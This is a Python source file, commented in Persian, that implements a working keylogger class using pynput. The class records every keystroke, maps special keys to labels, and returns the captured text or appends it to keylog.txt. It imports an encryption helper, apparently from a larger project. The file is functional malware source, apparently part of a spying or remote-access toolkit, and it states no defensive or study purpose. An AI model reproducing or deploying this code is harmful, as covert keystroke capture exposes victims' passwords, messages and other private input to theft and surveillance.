from pynput import keyboard
import threading
import time
import json
import os
import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from utils.encrypt import encrypt_message

class Keylogger:
    def __init__(self, log_file="keylog.txt"):
        self.log_file = log_file
        self.log_text = ""
        self.running = False
        self.listener = None
        
    def on_press(self, key):
        """وقتی کلیدی فشرده می‌شه"""
        try:
            # کلیدهای عادی
            self.log_text += key.char
        except AttributeError:
            # کلیدهای ویژه
            special_keys = {
                keyboard.Key.space: " ",
                keyboard.Key.enter: "\n",
                keyboard.Key.tab: "\t",
                keyboard.Key.backspace: "[BACKSPACE]",
                keyboard.Key.shift: "[SHIFT]",
                keyboard.Key.ctrl: "[CTRL]",
                keyboard.Key.alt: "[ALT]",
                keyboard.Key.cmd: "[WIN]",
                keyboard.Key.esc: "[ESC]",
                keyboard.Key.up: "[UP]",
                keyboard.Key.down: "[DOWN]",
                keyboard.Key.left: "[LEFT]",
                keyboard.Key.right: "[RIGHT]",
            }
            if key in special_keys:
                self.log_text += special_keys[key]
            else:
                self.log_text += f"[{key.name.upper()}]"
    
    def start(self):
        """شروع کی‌لاگر"""
        if self.running:
            return
        
        self.running = True
        self.log_text = ""
        
        # شروع listener در یک ترد جداگانه
        self.listener = keyboard.Listener(on_press=self.on_press)
        self.listener.start()
        print("[+] Keylogger started")
    
    def stop(self):
        """متوقف کردن کی‌لاگر"""
        self.running = False
        if self.listener:
            self.listener.stop()
        print("[+] Keylogger stopped")
    
    def get_logs(self):
        """دریافت لاگ‌ها و پاک کردن بافر"""
        logs = self.log_text
        self.log_text = ""  # پاک کردن بعد از دریافت
        return logs
    
    def save_logs_to_file(self):
        """ذخیره لاگ‌ها در فایل"""
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(self.log_text)
        self.log_text = ""

# نمونه برای تست
if __name__ == "__main__":
    kl = Keylogger()
    kl.start()
    print("Keylogger running for 10 seconds...")
    time.sleep(10)
    logs = kl.get_logs()
    print(f"Logs: {logs}")
    kl.stop()
    